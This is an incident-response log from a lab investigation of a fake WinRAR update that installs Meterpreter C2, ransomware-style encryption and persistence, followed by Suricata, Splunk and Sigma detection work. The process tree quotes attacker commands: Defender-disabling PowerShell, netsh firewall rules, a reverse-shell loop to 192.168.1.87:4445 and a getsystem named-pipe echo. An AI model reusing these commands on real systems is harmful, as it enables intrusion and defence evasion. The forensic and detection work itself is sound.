# Investigation log: attack run of 3 Dec 2026 (PC1_V)

All times **PST (UTC-8), victim clock**, unless marked otherwise. KB = 1000 bytes. Host clock is Egypt Standard Time (PST + 10 h).
Verdicts: Confirmed / Inferred / Not proven.

## 0. Environment facts found after the attack
- VirtualBox shared folder `nta` (Z: in the VMs) points to `C:\Users\Fayez\Desktop\New folder\vmshare`, **not** to `prg DEPI\vmshare`. `prg DEPI` is a copy made 3 Dec 16:27 host time. Raw VM outputs land in `New folder\vmshare`; working copies are made into `prg DEPI\Project`.
- No VM snapshots exist (`VBoxManage showvminfo`): the victim was cleaned by hand, not restored.
- Earlier test activity on PC1_V today (before the Splunk clean at 03:51): alert tests 01:52–02:13 (TCP connects to 192.168.1.87:4444/4445, EICAR, HKCU Run test), W3 scan capture 01:40. Not part of this run.

## 1. PCAP
| Item | Value |
|---|---|
| File | `Project\pcap\PC1_V_attack_2026-12-03.pcapng` (copy of `New folder\vmshare\pcap\...`, hashes equal) |
| SHA256 | `bf3620e93527fb74dfebb13192c34e0d553837de81df8d04f4ce86dbfbf3a954` |
| Capture | dumpcap 4.6.7 on PC1_V; 369,333 packets; 622,164,516 bytes; 555.087 s |
| Window | 10:41:46.700 → 10:51:01.787 PST |
| Saved | by the analyst from the open Wireshark "Save As" dialog on PC1_V at 10:56 PST |
Command: `capinfos -A -T -m <pcap>`

**Capture loss:** the attachment download (stream 6) contains only 1,992,345 of 4,255,744 payload bytes; 120 lost/retransmitted segments in stream 6 (`tcp.stream==6 && (tcp.analysis.lost_segment || tcp.analysis.ack_lost_segment || tcp.analysis.retransmission)`). Byte counts from this PCAP are therefore **lower bounds** for streams with loss. Stream 24/25 (:4444) show **0** lost segments.

## 2. Network findings (tshark; scripts in `Project\scripts`)
Per-port bytes from `tcp.len` (`python -I scripts/bytes_per_stream.py <pcap> exports/tshark/streams_tcp.csv`):

| Peer:port | Streams | Victim → peer | Peer → victim | Verdict |
|---|---|---|---|---|
| 192.168.1.87:4444 | 2 (24, 25) | **273,851,134 B (273.85 MB)** | 991,526 B (0.99 MB) | Malicious C2 (Meterpreter). Outbound volume is **confirmed by direction**; content encrypted, not inspected |
| 192.168.1.87:4445 | 150 SYN, 150 RST | 0 | 0 | PowerShell reverse shell retries, port closed. 15 bursts × 10 SYN, every 32.1–32.6 s, 10:43:19 → 10:50:50 |
| 192.168.1.87:8025 | 8 | 10,468 B | 57,501,343 B | MailHog web UI (lure + attachment download) |
| 192.168.1.187:9997 | 19 | 100,930,219 B | 3,384 B | Splunk UF → indexer: normal (lab logging) |
| 213.158.179.195/.232:80 | 3 | 65,199 B | 154,749,083 B | Windows Update delivery (`/filestreamingservice/files/...`): normal |
| 192.168.56.101:8089 | 8 | 0 | 0 | SYN to old November lab IP, no answer, every ~60–80 s: UF deployment-client leftover (misconfiguration, not malicious) |

Checks: `tshark -Y "ip.src==192.168.1.152 && tcp.dstport==4444" -T fields -e tcp.len` sum = 273,851,134; `ip.src==192.168.1.87 && tcp.srcport==4444` sum = 991,526.

Delivery in this run: **MailHog attachment, not GoPhish/HTTP :8080.** No `/track?rid=` and no :8080 traffic in this capture (`http.request` list in `exports/tshark/http_requests.txt`).
- 10:41:53 frame 12759 `GET /` MailHog UI (stream 2)
- 10:42:07 frame 37802 `GET /api/v1/messages/tMP_Yp-...@mailhog.example`
- 10:42:14 frame 50967 `GET /api/v1/messages/.../mime/part/1/download` → `200 OK`, `Content-Disposition: attachment; filename="WinRAR_Update_v7.01.exe"`, `Content-Type: application/x-msdos-program`, chunk size `40f000` = 4,255,744 bytes, body begins `MZ`. Server `Date: 18:42:06 GMT` = 10:42:06 PST on Kali, victim clock 10:42:14 → Kali ≈ 8 s behind the victim.
- First 1,992,345 captured bytes are identical to the victim's `WinRarUpdate.exe` (script `extract_http_response.py` + byte compare). Full hash from PCAP: **not possible** (capture loss).
- First C2 connection: stream 24, frame 71175, 10:43:04.428, victim:51158 → 192.168.1.87:4444 (PID 9624); stream 25, 10:43:08.675, :51159 (PID 4680). Both still ESTABLISHED at 11:31 (victim `Get-NetTCPConnection`).

## 3. Host findings (PC1_V, read-only collection `collect_victim.ps1`, `collect_victim_state.ps1`)
Raw results: `New folder\vmshare\results\PC1_V_20261203_110328` (EVTX + CSV), copies in `Project\exports\victim`.

**Sysmon gap again:** Sysmon operational log is 512 MB but its **oldest event is 10:50:22** (checked 11:03). The attack window was overwritten locally within ~20 minutes. Last 2,000 events: EID 12 = 1,741, EID 10 = 220 (VBoxService.exe 526 image refs). The config (`sysmonconfig-soc-lab.xml`, hash A3195C4E…) uses exclude-only rules, so registry events flood the log. Sysmon for the attack must come from **Splunk (index depi)**.

Process tree (Security 4688 with command line; `python -I scripts/sec_tree.py ... exports/victim/process_tree_4688.csv`):
| Time | PID ← PPID | Process | Detail |
|---|---|---|---|
| 10:32:42 | 6992 ← 4272 explorer | cmd.exe | `/c start C:\Users\Soso\AppData\Local\Temp\VlVXUn.exe` — **before the capture**; file no longer present at 11:31. Not proven what it was |
| 10:42:36 | 8468 ← 1216 msedge | WinRAR_Update_v7.01.exe | medium integrity |
| 10:42:40 | 9132 ← 1216 msedge | WinRAR_Update_v7.01.exe | **high** integrity (elevated) |
| 10:42:40 | 3812 ← 1216 msedge | WinRAR_Update_v7.01.exe | medium |
| 10:42:40 | 5740 ← 9132 | powershell.exe | hidden `Set-MpPreference -DisableRealtimeMonitoring/IOAV/ScriptScanning $true` |
| 10:42:41 | 9624 ← 9132 | WinRarUpdate.exe | %APPDATA%\Microsoft\Windows copy |
| 10:42:41 | 9904 ← 9132 | cmd.exe | `timeout /t 2 & del ...Downloads\WinRAR_Update_v7.01.exe` |
| 10:42:41 | 11696, 9900, 2256, 8736, 5548, 9912 ← 9624 | powershell / netsh ×4 / schtasks | Defender off attempt; rules 4444 in/out, 4445 out, program allow; task `WindowsRarUpdate /sc onlogon /rl HIGHEST` |
| 10:42:43 | — | 4698 | task `\WindowsRarUpdate` created |
| 10:42:44 | 9692 ← 1216 msedge | WinRAR_Update_v7.01.exe | high (second elevated run) |
| 10:42:46 | 4680 ← 9692 | WinRarUpdate.exe | second copy instance; repeats the chain at 10:42:53 |
| 10:42:52 / :56 | 4556 ← 9624, 10132 ← 4680 | winrar-x64-701.exe (Temp) | decoy, signed win.rar GmbH (valid), SHA256 C5B5DEF1…FC9A; 10:43:04 `uninstall.exe /setup` |
| 10:42:57 / 10:43:02 | 11272 ← 9624, 9860 ← 4680 | powershell.exe | `while($true){TCPClient('192.168.1.87',4445) ... iex ... Start-Sleep 30}` |
| 10:44:29 | 10572 ← 672 services | cmd.exe (SYSTEM) | 4697 service `rylubd`: `cmd.exe /c echo rylubd > \\.\pipe\rylubd` (getsystem named-pipe impersonation) |
Count (do not merge): WinRAR_Update_v7.01.exe process starts = **4** (8468, 9132, 3812, 9692); full malicious chains = **2** (from the two elevated instances); WinRarUpdate.exe instances = **2** (9624, 4680).

Defender: Operational log 10:43:07–10:43:14, **12 × EID 5013** "Tamper Protection blocked a change" (DisableRealtimeMonitoring ×4, DisableIOAVProtection ×4, DisableScriptScanning ×4). **No 1116/1117** (no detection). At 11:31 `Get-MpComputerStatus`: RealTimeProtectionEnabled=False, IOAV=False, BehaviorMonitor=False, IsTamperProtected=True; `Get-MpPreference` DisableRealtimeMonitoring=True. How RTP ended up off is **not proven** yet (no 5001/5007 in Defender log since 10:30) → check Splunk / earlier Defender events.

Encryption (T1486), Confirmed: 6 `.locked` files, all LastWriteTime 10:42:41: `Downloads\Nexora_Capstone_Form_Filled.pdf.locked`, `desktop.ini.locked`, `Sysmon\{Eula.txt,Sysmon.exe,Sysmon64.exe,Sysmon64a.exe}.locked`; note `README_Black_Eagle.txt` created 10:42:41, rewritten 10:42:53 (second chain). XOR 0x5A on a **copy** of the PDF gives SHA256 `6c715a3e…3b0a`, identical to the Desktop original. Security 4663 has no Downloads events (no SACL on that folder): gap.

Persistence, Confirmed: HKCU Run `WindowsRarUpdate` → WinRarUpdate.exe; task `\WindowsRarUpdate` RunLevel Highest, user Soso.

Firewall: Firewall log 2097 "Windows Telemetry" added 10:42:45 and 10:43:00 (netsh.exe). On the victim now: 55 "Windows Telemetry", 18 "Windows Update Service", 9 "WinRAR Application" rules. Older 2097 events for the same names on 25, 28, 30 Nov and 2 Dec (host-day grouping) → **most of these rules are left over from earlier runs; the 3 Dec baseline note ("no malware firewall rules") was wrong.**

Payload hash (victim copy): `WinRarUpdate.exe` 4,255,744 B, SHA256 `8166b83c45ad29f3cf92a48298ed74b447f638981a86d8b1f869b855571f84e6`, not signed. Defanged copy in `Project\evidence_payload`.

## 4. Live state at 11:31 PST (attack still active)
- Two Meterpreter sessions on :4444 still ESTABLISHED (PIDs 9624, 4680); two PowerShell loops (11272, 9860) still retrying :4445.
- Defender real-time protection off; persistence in place. No containment done (needs the system owner's decision).

## 5. Decisions / commands log
- 20:56 host: saved the open Wireshark capture on PC1_V as `Z:\pcap\PC1_V_attack_2026-12-03.pcapng` (user had stopped capture and left Save As open).
- Approved the UAC consent prompt for Windows PowerShell inside PC1_V (lab VM, user asked for full control) to run read-only collection.
- Stopped the slow Sysmon flattening step (EVTX copy kept); Sysmon analysis moves to Splunk.
- `--export-objects http` produced 17,296 junk objects (non-HTTP 4444 traffic mis-dissected) and the Windows Update chunks: deleted that export folder (my own output) and rebuilt the attachment from `follow,tcp,raw,6` instead.

## Suricata offline replay on Server_SPL (3 Dec 2026, 12:11–12:20 PST)
Command: `suricata.exe -c suricata.yaml -r <pcap> -l <dir> -k none` (Suricata 8.0.8, ET Open + local.rules; live config not changed). Outputs: `exports/suricata/`.
Why: live Suricata (`-i 192.168.1.187`) saw zero victim↔attacker flows — sensor placement (it only sees traffic to/from the server). Verdict: Confirmed (12,927 network events, none between .152 and .87).

| Set | Alerts | Notes |
|---|---|---|
| Attack PCAP, default config | 7: 1000001 ×2 (4444, 10:43:11), 1000006 ×2 (4445 SYN loop, 10:43:53), 1000002 ×2 (4445 RST, 10:43:54), 1000005 ×1 (>500 KB out on 4444, 10:46:51) | 0 ET Open hits. Delivery missed. |
| Attack minus .87 (clean, 314,356 pkts) | 0 | false-positive test incl. 100 MB Splunk forwarding + Windows Update |
| W1 baseline minus .87 (clean, 131,969 pkts) | 0 | |
| W1 "baseline" as given | 36 (4444, 4445, rid=, scan, .exe) | **Not clean** — all 3 Desktop "baseline" PCAPs contain 4444/4445 traffic. Cannot serve as clean baseline as-is. |

Why the EXE delivery was missed (Confirmed):
1. MailHog TCP stream 6 (51137→8025) has no SYN in the capture (connection opened before 10:41:46); `stream.midstream` is false → Suricata skips app-layer on it.
2. The download was request 7 on that keep-alive connection after 9.7 MB of earlier responses; `stream.reassembly.depth: 1 MiB`, response-body-limit 100 KiB.
3. Rule 1000003 needs the URI to end in `.exe`; MailHog URI ends `/download` (filename only in Content-Disposition).
4. Capture loss (INVALID_GAP) on stream 6: Suricata parsed the download request (10:42:14.905) but no response.

Tuned test (`--set stream.midstream=true stream.reassembly.depth=16mb response-body-limit=16mb`, not applied to live): MailHog HTTP parsed (25 http, 20 fileinfo).

New rules (`detections/suricata_new_local.rules`), tested:
| SID | Logic | Attack default | Attack tuned | Clean ×2 (both configs) | Verdict |
|---|---|---|---|---|---|
| 1000009 | response header attachment filename=*.exe | 0 | 0 (response not parsed — capture gap) | 0 | Not proven on this capture |
| 1000010 | file.data contains `TVqQAAMAAAAEAAAA` (base64 MZ) | 0 | 2 (10:41:57 :51140, 10:42:02 :51137) | 0 | Confirmed with tuning |
| 1000011 | 4444 session with client upload >10 MB | 1 (10:47:01) | 1 | 0 | Confirmed |

EVE timestamps carry `-0900` although the VM is PST (-0800): Splunk `_time` = PST + 1 h for sourcetype suricata. Offline EVE for attack/baseline/clean sets is under `C:\NTA\suricata-offline\*` (monitored by nta_lab → index=network, separated by `source`). Tuning runs are under `C:\NTA\tuning_test` (not ingested).
Also seen: `threshold.config` missing (warning only); rule 1000006 warns "SYN-only … disabling toclient".

## nta_lab alerts during the attack (Splunk _internal, scheduler + sendmodalert; export `exports/splunk/D-11_alert_fires_webhook_REDACTED.csv`, screenshots D-10, D-11)
Window 10:35–12:30 PST, 21 scheduled runs each, all status=success.
| Alert | First fire (PST) | Results | Verdict |
|---|---|---|---|
| Threat intel match (IOC lookup) | 10:43:34 (also 10:48:20, 10:53:09) | 3 / 6 / 6 | Fired |
| Persistence (Run key or scheduled task) | 10:44:58 | 4 | Fired |
| C2 connection to 4444-4445 (Sysmon EID 3) | 10:45:08 | 1 | Fired (~2 min after first 4444 at 10:43:04) |
| Suspicious process from user-writable path | 10:47:18 | 2 | Fired |
| Hidden or encoded PowerShell | 10:49:25 (again 11:47:07) | 9 | Fired |
| Port scan (IDS 1000008 / fan-out) | 11:10:01 | — | Fired, webhook timed out |
| Defender detection or tampering | — | 0 | **Missed** — 12× 5013 at 10:43:07–14 not matched (to check SPL) |
| Large outbound transfer (Suricata flow) | — | 0 | **Missed** — live Suricata blind to .152↔.87 |
| Suricata alert | — | 0 | **Missed** — same cause; offline EVE indexed later with _time +1 h, outside -15m window |

Webhook to Shuffle (Splunk side): 25 POSTs, 19 HTTP 200, 6 failed with WinError 10060 (connect timeout ~22 s, exit code 2). No retry by Splunk's webhook action. Shuffle-side run status (FINISHED/ABORTED) not yet verified — needs the Shuffle UI (user sign-in).

## New Splunk detections — tested in Server_SPL Splunk (screenshot D-13, SPL `detections/splunk_new_detections.spl`)
| Detection | Attack 10:30–11:00 | Clean 04:00–10:30 | First–last (PST) | Verdict |
|---|---|---|---|---|
| D1 ransom note created (Sysmon 11) | 4 | 0 | 10:42:42–10:47:00 | Confirmed |
| D2 netsh advfirewall add rule (Sysmon 1) | 16 | 0 | 10:42:41–10:42:53 | Confirmed |
| D3 service echo to named pipe (7045) | 1 | 0 | 10:44:29 | Confirmed |
| D3b cmd echo to pipe (Sysmon 1) | 1 | 0 | 10:44:29 | Confirmed |
| D4 Tamper Protection block (Defender 5013) — missing from existing Defender alert | 12 | 0 | 10:43:07–10:43:14 | Confirmed |
| D5 lsass access from C:\Users\* (Sysmon 10) | 4 | 0 | 10:46:16 | Confirmed |
Not yet saved as scheduled alerts in nta_lab (changes the server's config — awaiting user OK). D1 count 4 vs 2 README creations seen earlier: the 2 extra at up to 10:47:00 still to be identified.

## Applied to live Server_SPL (approved by the team lead, 3 Dec 2026 12:40–12:55 PST)
Backups: `C:\NTA\backup_20261203_124001\` (suricata.yaml, local.rules, savedsearches.conf), `C:\NTA\suricata.yaml.before_midstream_*`, `C:\NTA\savedsearches.conf.before_fp_fix_*`.
Suricata (live, `-i 192.168.1.187`):
- local.rules + SIDs 1000009, 1000010, 1000011 (now 1000001–1000011).
- suricata.yaml: line 1729 `midstream: true` (was `#midstream: false`), line 1738 `depth: 16 MiB` (was 1 MiB), line 1143 `response-body-limit: 16 MiB` (was 100 KiB).
- `suricata -T` OK; service restarted 12:54:35; 53,118 rules loaded, 0 failed; eve.json writing. (First restart at 12:41:25 predated the midstream change — second restart confirmed.)
- Limitation unchanged: the sensor only sees traffic to/from 192.168.1.187 → still blind to victim↔attacker traffic unless a SPAN/mirror or a sensor on the victim segment is added.
Splunk nta_lab (reloaded via /debug/refresh, no restart):
- Defender alert: EventCode 5013 added (signature "Defender Tamper Protection blocked a change").
- New scheduled alerts (webhook action copied from the Persistence alert, 30 m suppression): Ransom note created (Sysmon 11); Firewall rule added by netsh (Sysmon 1); getsystem named-pipe service (7045 or Sysmon 1); lsass access from user-writable path (Sysmon 10).
- Verified with `| savedsearch` over last 24 h (screenshots D-14, D-15, D-15b, D-16).
- False positives found and fixed: lsass alert hit MsMpEng.exe (C:\ProgramData\Microsoft\Windows Defender\platform\…) 15× from 06:18 → Defender path excluded; netsh alert hit conhost.exe child (8×) → requires `advfirewall firewall add rule` in the process's own CommandLine. After fix: netsh 4 rules ×2 chains, lsass only WinRarUpdate.exe (4 at 10:46:16).
- Known benign hit kept: ransom-note alert also matches 2 Readme-type files created by decoy winrar-x64-701.exe (10:43:02–10:47:00).
Shuffle: webhook target is the cloud service https://shuffler.io (not local). Splunk side: 19/25 POSTs HTTP 200, 6 connect timeouts. Shuffle run status (FINISHED) not verified — needs a signed-in shuffler.io session (cookie banner + sign-in).

## Shuffle verification (shuffler.io, workflow "NTA - Splunk Alert Triage", opened in Server_SPL Edge after user sign-in, 3 Dec 2026 ~13:00 PST)
Workflow: Splunk alert webhook → Build incident record (Shuffle Tools). Screenshots D-17 … D-24b.
- Runs listed: 18, all FINISHED; Aborted filter: 0. Times (PST): 10:44:30, 10:44:33, 10:45:06, 10:47:11, 10:47:16, 10:47:30, 10:47:33, 10:48:13, 10:48:16, 10:48:18, 10:48:21, 10:48:26, 10:48:28, 10:49:23, 10:53:07, 11:47:02, 11:47:05, 12:51:02.
- 17 match Splunk webhook HTTP 200s one-to-one (≈1 s earlier than Splunk's "responded 200" log line). Splunk 200s at 10:43:34 and 10:44:04 are not in the list — Not proven (list may be capped).
- Splunk's 6 timeouts (WinError 10060) have no Shuffle run → those alerts never reached Shuffle (no retry).
- 3 runs show a warning: node "Build incident record" shuffle_variable_error — missing `exec.result.dest_ip` (2×, last 12:51:05 PST), `exec.result.severity` (4×, last 10:47:17), `exec.result.mitre` (1×, 10:47:11). Cause: alerts did not all emit the same fields.
- Fix applied (srv_apply5.ps1, backup C:\NTA\savedsearches.conf.before_field_norm_*): all 14 NTA searches now end with fillnull for host/src_ip/dest_ip/dest_port/mitre + default severity (C2 → T1571;T1573.001 critical; Suspicious process → T1204.002;T1036.005 high). **Pending Splunk reload — Splunk web session expired; needs user sign-in.**

## New event on the victim after the attack (Confirmed)
- 12:49:40 Defender 5013: Tamper Protection blocked `DisableRealtimeMonitoring = 1 -> 0` (i.e. a change toward re-enabling), 12:49:41 NisSrv.exe started by services.exe + 5007, **12:50:07 5000 = real-time protection ENABLED again**. No PowerShell/malware process at that moment. Inferred: Windows auto re-enable or UI action — not the malware.
- No 1116/1117 since 12:45 → Defender has not detected the still-running malware even with RTP back on.
- The new 5013 rule produced a false positive on this re-enable (Shuffle run 12:51:02). Fixed: Defender alert now `NOT (EventCode=5013 "-> 0")`; verified it returns only the 12 attack 5013s (10:43:07–10:43:14) + 5001 at 10:12:32 (screenshot D-22).

## Field normalisation loaded + end-to-end test (user re-signed in to Splunk, 3 Dec 2026 13:05–13:31 PST)
- savedsearches reloaded (/debug/refresh). `| savedsearch` check (D-25): C2 alert now mitre T1571;T1573.001, Suspicious process T1204.002;T1036.005, Defender dest_ip "n/a" — every alert emits host/src_ip/dest_ip/dest_port/mitre/severity.
- Scheduler 12:45–13:20 (D-27, D-27b): all 14 NTA alerts run every 5 min, status success, incl. the 4 new ones.
- End-to-end: "NTA - Pipeline test" temporarily enabled (disabled=0 + enableSched=1) 13:17:25 → disabled again 13:26:41 (original state restored, reloaded). Splunk side (D-28, D-28b): 13:22 timeout (exit 2, 33 s), 13:23 success (exit 0), 13:24 WinError 10060. Shuffle side (D-29): runs 13:25:51, 13:27:10, 13:28:30, 13:29:10 (real time), all FINISHED, no warning; payload contains every field (mitre "test"). → Field errors fixed: Confirmed.
- Note: a Splunk-side timeout does not always mean "not delivered" — 4 Shuffle runs vs 2 Splunk exit-0 in the same window (Inferred: Shuffle received the POST but the response timed out).
- Reliability: Server_SPL → shuffler.io (cloud, over bridged Wi-Fi) fails intermittently (10060 timeout, 10054 reset at 12:55:03). Splunk webhook action has no retry. Recommendation: local Shuffle / queue with retry, or alert_actions retry wrapper.

## Clock drift on Server_SPL (Confirmed)
- 13:29 real PST: payload `_time` 1796333182 = 13:26:22 real, Shuffle start 13:29:10 → Server_SPL clock ≈ 2 min 48 s behind real time. VM taskbar showed 13:27–13:28 when the host read 13:30–13:31 PST.
- During the attack (10:44–10:53) Shuffle run times matched Splunk to ~1 s → attack-window timeline unaffected. Earlier log oddity (srv_replay2 header 12:03:33 after a 12:11 run) also points to clock jumps. Recommendation: fix VirtualBox time sync / w32time on Server_SPL.

## Still open
- "NTA - Large outbound transfer (Suricata flow)" and "Port scan" returned results=1 (no webhook sent — suppressed or not triggered) between 12:48 and 13:18: source to identify (likely offline-replay EVE indexed into network with +1 h _time).

## W1–W3 network analysis (tshark only; `scripts/w1_w3_analysis.py`, outputs `exports/w1_w3/`)
- Clean baseline = W1 capture minus attacker (`clean_W1_no_attacker.pcapng`): 28 Nov 2026 03:48:34–04:17:43 PST, 131,969 packets. Top traffic: Windows Update over HTTP (2.au.download.windowsupdate.com 1,095 requests), QUIC/UDP 443 (597 flows), Splunk UF 9997 (424 SYN), DNS 222 queries (www.bing.com, v10.events.data.microsoft.com), 116 SYN to 192.168.56.101:8089 unanswered (old deployment server). The W1 file as given is **not clean** (has 4444/4445 traffic).
- Filter cheat sheet: 28 display filters tested on clean baseline vs attack (`W1_filter_cheatsheet_tested.csv`). E.g. `tcp.port==4444` 0 vs 12,888 frames; `ip.src==192.168.1.152 && ip.dst==192.168.1.87 && tcp.len>0` 0 vs 6,769 frames / 274,227,128 B (frame bytes); `frame contains "TVqQAAMAAAAEAAAA"` 0 vs 11.
- Annotated PCAP: `exports/w1_w3/W1_annotated_attack_2026-12-03.pcapng` (editcap -a, 10 frame comments; list in `W1_annotated_frames.txt`).
- Beaconing 4445 (Confirmed): 150 SYN in 15 bursts of 10, interval mean 32.23 s, sd 0.20 s, min 32.06, max 32.64, cv 0.6 %. Matches `Start-Sleep 30` + ~2.2 s of retries per burst.
- Scan detection (Confirmed): no source reached more than 5 distinct destination ports in any 10 s window in any PCAP. Suricata 1000008 (`flags:S`, ≥100 SYN/10 s by_src) fired 8× on the W1 file only from the victim's 4445 retry storm (1 port) → **false positive by design**: it counts SYNs, not distinct ports. Fix: do the scan test where distinct ports can be counted (Splunk on Suricata flow / Sysmon 3: `dc(dest_port)>=20 per src per 60 s`), keep 1000008 only as a low-severity hint.
- Exfil/C2 volume (Confirmed): victim → 192.168.1.87:4444 = 273,851,134 B TCP payload (2 sessions, 10:43:04–10:50:53); content encrypted (Meterpreter TLV/AES) → what was sent is **Not proven**.
- Clock note (Inferred): for the same two 4444 connections Sysmon 3 is 5.5 s and 5.1 s **earlier** than the dumpcap SYN (10:42:58.918 vs 10:43:04.428; 10:43:03.610 vs 10:43:08.676). Timeline keeps each tool's own time and states the offset.

## Sigma rules (`detections/sigma/*.yml`, tested with `scripts/sigma_test.py` on export S-04, 61,270 events)
| Rule | Pre-attack 10:30–10:42 | Attack 10:42–11:00 | First–last |
|---|---|---|---|
| ransom note / .locked by user-path process | 0 | 2 | 10:42:42–10:42:53 |
| netsh add rule | 0 | 8 | 10:42:41–10:42:53 |
| getsystem pipe (services → cmd echo pipe) | 0 | 1 | 10:44:29 |
| Defender 5013 (not re-enable) | 0 | 12 | 10:43:07–10:43:14 |
| lsass from C:\Users | 0 | 4 | 10:46:16 |
| PowerShell TCPClient + iex | 0 | 2 | 10:42:57–10:43:02 |
| schtasks onlogon to AppData | 0 | 2 | 10:42:41–10:42:53 |
| connection to 4444/4445 | 0 | 2 | 10:42:58–10:43:03 |
Limitation: no sigma-cli (no downloads); the evaluator implements only the modifiers used. The clean test window is short (11 min); the equivalent SPL was tested on 04:00–10:30 in Splunk (0 hits).

## W4 Ollama triage
7 prompts (`W4/prompt_library.json`) on llama3.2:3b at 127.0.0.1. Human validation (`W4/human_validation.md`): 21 claims → 6 correct, 5 partly, 10 wrong (MITRE IDs, stage mapping, one changed time, invented path, overclaimed "sensitive data"). Only validated statements go into reports.
